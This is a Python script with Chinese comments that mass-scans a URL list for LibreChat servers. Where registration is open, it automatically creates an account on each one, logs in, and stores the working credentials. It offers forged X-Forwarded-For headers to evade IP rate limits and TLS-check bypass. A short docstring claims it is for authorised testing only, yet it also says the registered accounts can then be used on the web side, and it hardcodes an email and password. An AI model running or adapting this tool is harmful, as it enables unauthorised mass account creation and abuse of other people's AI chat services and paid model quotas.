#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
LibreChat 批量注册可用性检测（全变量版，无命令行参数，结果写文件）

用法:
    1. 改下面 ===== 运行配置 ===== 和 ===== 账号配置 =====
    2. 直接运行:  python batch_register.py

特点:
    - 屏幕只打印进度和最终汇总, 不会刷屏;
    - 每个目标的结果实时写入 result.txt, 中途中断也不丢;
    - 可注册账号写入 registerable.txt / accounts.jsonl / accounts.json;
    - 注册成功但登录失败写入 registered.txt;
    - 完整结构化结果写入 register_results.json。

仅用于已获得授权的安全测试。



批量注册了，然后
4fucc@outlook.com
Passw0rd!123
登录之后就是个web端的可以弄
"""
import json
import os
import random
import re
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed

import requests
from requests.packages.urllib3.exceptions import InsecureRequestWarning

requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

# Windows 控制台默认 GBK, 避免中文进度/汇总打印报 UnicodeEncodeError
try:
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    sys.stderr.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass

# ============================== 运行配置 ==============================
URLS_FILE = r"C:\A-Work\LibreChat\url.txt"   # URL 列表文件, 一行一个; 支持相对/绝对路径
URLS = []                # 也可以直接把 URL 填在这个列表里, 例如 ["http://1.2.3.4:3080"]
                         # 列表非空时优先用列表, 忽略 URLS_FILE

THREADS = 20             # 并发线程数
TIMEOUT = 10             # 单请求超时(秒)
CHECK_ONLY = False       # True = 只探测是否开放注册, 不创建账号
FORCE = False            # True = 非 LibreChat / 探测失败也尝试注册
USE_XFF = False          # True = 每个请求伪造不同 X-Forwarded-For, 绕过目标 IP 限流
VERIFY_TLS = False       # False = 忽略自签证书错误; True = 校验证书
PROXY = None             # 例如 "http://127.0.0.1:8080"; 不用就 None
OUTDIR = "."             # 结果输出目录

VERBOSE = False          # False = 屏幕只显示进度; True = 每个 URL 都打印一行
PROGRESS_EVERY = 50      # 非 VERBOSE 时, 每处理 N 个目标打印一次进度
RESULT_TXT = r"C:\A-Work\LibreChat\result.txt"          # 每个目标的逐行结果(实时写入)
REGISTERABLE_TXT = r"C:\A-Work\LibreChat\registerable.txt"  # 可注册且可登录的 URL
REGISTERED_TXT = r"C:\A-Work\LibreChat\registered.txt"      # 注册返回成功但登录失败的 URL
ACCOUNTS_JSONL = r"C:\A-Work\LibreChat\accounts.jsonl"      # 可用账号, 一行一个 JSON(实时写入)

# ============================== 账号配置 ==============================
# 注册表单里的四项数据, 直接在这里改。
NAME = "111121"
USERNAME = "111121"
EMAIL = "4fucc@outlook.com"
PASSWORD = "Passw0rd!123"

# 目标提示 "The email address provided cannot be used" 时, 说明目标开了注册邮箱
# 域名白名单, 把 EMAIL 换成它允许的域名(通常是目标自己的域名)后重跑。
# 约束: 密码至少 8 位; 姓名至少 3 位; 用户名只能是字母/数字/下划线。
# ======================================================================

UA = ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

BASE_HEADERS = {
    "User-Agent": UA,
    "Accept": "application/json, text/plain, */*",
    "Accept-Language": "en-US,en;q=0.9",
}

MSG_DOMAIN_NOT_ALLOWED = "The email address provided cannot be used"
MSG_EMAIL_IN_USE = "Email already exists"

print_lock = threading.Lock()
file_lock = threading.Lock()

_fh_result = None
_fh_registerable = None
_fh_registered = None
_fh_accounts = None


def log(msg):
    with print_lock:
        print(msg, flush=True)


def status_tag(r):
    if r["register_ok"]:
        return "[+] 可注册可登录"
    if r.get("registered"):
        return "[~] 注册成功但登录失败"
    if r["registration_enabled"] is True:
        return "[~] 开放注册(未确认)"
    if r["librechat"]:
        return "[-] LibreChat/注册关闭"
    return "[?] 非目标/不可达"


def write_line(fh, line):
    with file_lock:
        fh.write(line + "\n")
        fh.flush()


def open_outputs():
    global _fh_result, _fh_registerable, _fh_registered, _fh_accounts
    os.makedirs(OUTDIR, exist_ok=True)
    _fh_result = open(os.path.join(OUTDIR, RESULT_TXT), "w", encoding="utf-8")
    _fh_registerable = open(os.path.join(OUTDIR, REGISTERABLE_TXT), "w", encoding="utf-8")
    _fh_registered = open(os.path.join(OUTDIR, REGISTERED_TXT), "w", encoding="utf-8")
    _fh_accounts = open(os.path.join(OUTDIR, ACCOUNTS_JSONL), "w", encoding="utf-8")
    _fh_result.write("# LibreChat batch register  %s\n" % time.strftime("%Y-%m-%d %H:%M:%S"))
    _fh_result.write("# 状态\tURL\t详情\n")


def close_outputs():
    for fh in (_fh_result, _fh_registerable, _fh_registered, _fh_accounts):
        try:
            fh.close()
        except Exception:
            pass


def record_result(r):
    """把单个目标的结果实时写入文件, 屏幕只按配置输出。"""
    tag = status_tag(r)
    detail = (r.get("detail") or "").replace("\t", " ").replace("\n", " ")
    write_line(_fh_result, "%s\t%s\t%s" % (tag, r["url"], detail))

    if r["register_ok"]:
        write_line(_fh_registerable, r["url"])
        acct = r.get("account") or {}
        write_line(_fh_accounts, json.dumps(acct, ensure_ascii=False))
    elif r.get("registered"):
        write_line(_fh_registered, r["url"])

    if VERBOSE:
        log("%s %s  %s" % (tag, r["url"], detail[:200]))


def build_creds():
    return {
        "email": EMAIL,
        "name": NAME,
        "username": USERNAME,
        "password": PASSWORD,
        "confirm_password": PASSWORD,
    }


def normalize_url(raw):
    u = raw.strip()
    if not u or u.startswith("#"):
        return None
    if not re.match(r"^https?://", u, re.I):
        u = "http://" + u
    return u.rstrip("/")


def maybe_xff():
    if not USE_XFF:
        return None
    return "%d.%d.%d.%d" % (random.randint(1, 223), random.randint(0, 255),
                            random.randint(0, 255), random.randint(1, 254))


def session_for(base):
    s = requests.Session()
    s.verify = VERIFY_TLS
    s.headers.update(BASE_HEADERS)
    if PROXY:
        s.proxies.update({"http": PROXY, "https": PROXY})
    return s


def json_or_text(resp, limit=300):
    try:
        data = resp.json()
        if isinstance(data, (dict, list)):
            return json.dumps(data, ensure_ascii=False)[:limit]
    except Exception:
        pass
    return (resp.text or "").replace("\n", " ")[:limit]


def probe_config(sess, base):
    hdrs = dict(BASE_HEADERS)
    xff = maybe_xff()
    if xff:
        hdrs["X-Forwarded-For"] = xff
    try:
        r = sess.get(base + "/api/config", headers=hdrs, timeout=TIMEOUT, allow_redirects=True)
    except requests.RequestException as e:
        return False, None, "config_error: %s" % e.__class__.__name__
    if r.status_code != 200:
        return False, None, "config_http_%s" % r.status_code
    try:
        data = r.json()
    except ValueError:
        return False, None, "config_not_json"
    if not isinstance(data, dict):
        return False, None, "config_unexpected"
    is_lc = any(k in data for k in ("appTitle", "serverDomain", "registrationEnabled",
                                    "emailLoginEnabled", "socialLoginEnabled"))
    reg = data.get("registrationEnabled")
    title = data.get("appTitle") or data.get("serverDomain") or ""
    detail = "librechat=%s title=%r registrationEnabled=%s" % (is_lc, title, reg)
    return is_lc, reg, detail


def attempt_login(sess, base, creds):
    hdrs = dict(BASE_HEADERS)
    hdrs["Content-Type"] = "application/json"
    xff = maybe_xff()
    if xff:
        hdrs["X-Forwarded-For"] = xff
    try:
        r = sess.post(base + "/api/auth/login",
                      json={"email": creds["email"], "password": creds["password"]},
                      headers=hdrs, timeout=TIMEOUT, allow_redirects=False)
    except requests.RequestException as e:
        return False, "login_error: %s" % e.__class__.__name__
    try:
        data = r.json()
    except ValueError:
        data = {}
    token = data.get("token") if isinstance(data, dict) else None
    user = data.get("user") if isinstance(data, dict) else None
    if r.status_code == 200 and token:
        return True, "login=ok role=%s" % (user or {}).get("role")
    msg = ""
    if isinstance(data, dict):
        msg = data.get("message") or data.get("error") or ""
    return False, "login_http=%s msg=%s" % (r.status_code, str(msg)[:120])


def attempt_register(sess, base):
    creds = build_creds()
    hdrs = dict(BASE_HEADERS)
    hdrs["Content-Type"] = "application/json"
    hdrs["Origin"] = base
    hdrs["Referer"] = base + "/login"
    xff = maybe_xff()
    if xff:
        hdrs["X-Forwarded-For"] = xff
    try:
        r = sess.post(base + "/api/auth/register", json=creds, headers=hdrs,
                      timeout=TIMEOUT, allow_redirects=False)
    except requests.RequestException as e:
        return False, creds, "register_error: %s" % e.__class__.__name__

    body = json_or_text(r)
    detail = "register_http=%s body=%s" % (r.status_code, body)

    if MSG_DOMAIN_NOT_ALLOWED.lower() in body.lower():
        return False, creds, detail + " | 目标限制邮箱域名, 请改顶部 EMAIL 为它允许的域名"

    if r.status_code not in (200, 201):
        return False, creds, detail

    login_ok, login_detail = attempt_login(sess, base, creds)
    if not login_ok and MSG_EMAIL_IN_USE.lower() in body.lower():
        login_detail += " | 该邮箱已在目标上注册过, 用脚本顶部同一密码尝试登录"
    return login_ok, creds, detail + " | " + login_detail


def check_one(base):
    result = {
        "url": base,
        "reachable": False,
        "librechat": False,
        "registration_enabled": None,
        "registered": False,
        "login_ok": False,
        "register_ok": False,
        "detail": "",
        "account": None,
    }
    sess = session_for(base)
    is_lc, reg, detail = probe_config(sess, base)
    result["librechat"] = bool(is_lc)
    result["registration_enabled"] = reg
    result["reachable"] = not detail.startswith("config_error")
    result["detail"] = detail

    if CHECK_ONLY:
        return result
    if not is_lc and not FORCE:
        result["detail"] += " | skipped (not LibreChat)"
        return result
    if reg is False and not FORCE:
        result["detail"] += " | skipped (registration disabled)"
        return result

    ok, creds, reg_detail = attempt_register(sess, base)
    result["detail"] += " | " + reg_detail
    result["registered"] = "register_http=200" in reg_detail or "register_http=201" in reg_detail
    result["login_ok"] = bool(ok)
    result["register_ok"] = bool(ok)
    if ok:
        result["account"] = {
            "url": base,
            "email": creds["email"],
            "username": creds["username"],
            "password": creds["password"],
        }
    return result


def load_urls():
    seen = set()
    out = []
    raw_list = URLS if URLS else None
    if raw_list is None:
        if not os.path.isfile(URLS_FILE):
            print("[-] 找不到 URL 列表文件: %s" % os.path.abspath(URLS_FILE))
            print("    请修改脚本顶部的 URLS_FILE, 或直接把 URL 填进 URLS 列表")
            return []
        with open(URLS_FILE, "r", encoding="utf-8", errors="ignore") as f:
            raw_list = f.readlines()
    for line in raw_list:
        u = normalize_url(line)
        if u and u not in seen:
            seen.add(u)
            out.append(u)
    return out


def main():
    urls = load_urls()
    if not urls:
        return 1

    open_outputs()
    log("[*] 账号: name=%s username=%s email=%s" % (NAME, USERNAME, EMAIL))
    log("[*] 目标数量: %d, 线程: %d, 超时: %ss, 模式: %s"
        % (len(urls), THREADS, TIMEOUT, "仅探测" if CHECK_ONLY else "注册验证"))
    log("[*] 结果目录: %s" % os.path.abspath(OUTDIR))

    results = []
    done = 0
    total = len(urls)
    started = time.time()
    try:
        with ThreadPoolExecutor(max_workers=max(1, THREADS)) as pool:
            futures = {pool.submit(check_one, u): u for u in urls}
            for fut in as_completed(futures):
                try:
                    r = fut.result()
                except Exception as e:  # 兜底, 不让单目标异常中断
                    r = {"url": futures[fut], "reachable": False, "librechat": False,
                         "registration_enabled": None, "registered": False, "login_ok": False,
                         "register_ok": False, "detail": "unexpected: %r" % e, "account": None}
                results.append(r)
                record_result(r)

                done += 1
                if not VERBOSE and (done % PROGRESS_EVERY == 0 or done == total):
                    with print_lock:
                        sys.stdout.write("\r[*] 进度 %d/%d  已成功 %d   "
                                         % (done, total, sum(1 for x in results if x["register_ok"])))
                        sys.stdout.flush()
    finally:
        close_outputs()

    if not VERBOSE:
        sys.stdout.write("\n")

    results.sort(key=lambda x: (not x["register_ok"], x["url"]))
    ok = [r for r in results if r["register_ok"]]
    openreg = [r for r in results if r["registration_enabled"] is True]

    with open(os.path.join(OUTDIR, "register_results.json"), "w", encoding="utf-8") as f:
        json.dump(results, f, ensure_ascii=False, indent=2)
    with open(os.path.join(OUTDIR, "accounts.json"), "w", encoding="utf-8") as f:
        json.dump([r["account"] for r in ok], f, ensure_ascii=False, indent=2)

    elapsed = time.time() - started
    print("=" * 60)
    print("总数 %d | LibreChat %d | 开放注册 %d | 注册返回成功 %d | 可注册且可登录 %d"
          % (len(results), sum(1 for r in results if r["librechat"]),
             len(openreg), sum(1 for r in results if r.get("registered")), len(ok)))
    print("耗时 %.1fs | 结果目录: %s" % (elapsed, os.path.abspath(OUTDIR)))
    print("  %s          每个目标的逐行结果" % RESULT_TXT)
    print("  %s     可注册且可登录的 URL" % REGISTERABLE_TXT)
    print("  %s          注册成功但登录失败的 URL" % REGISTERED_TXT)
    print("  %s         可用账号(一行一个 JSON)" % ACCOUNTS_JSONL)
    print("  accounts.json / register_results.json")
    return 0


if __name__ == "__main__":
    sys.exit(main())
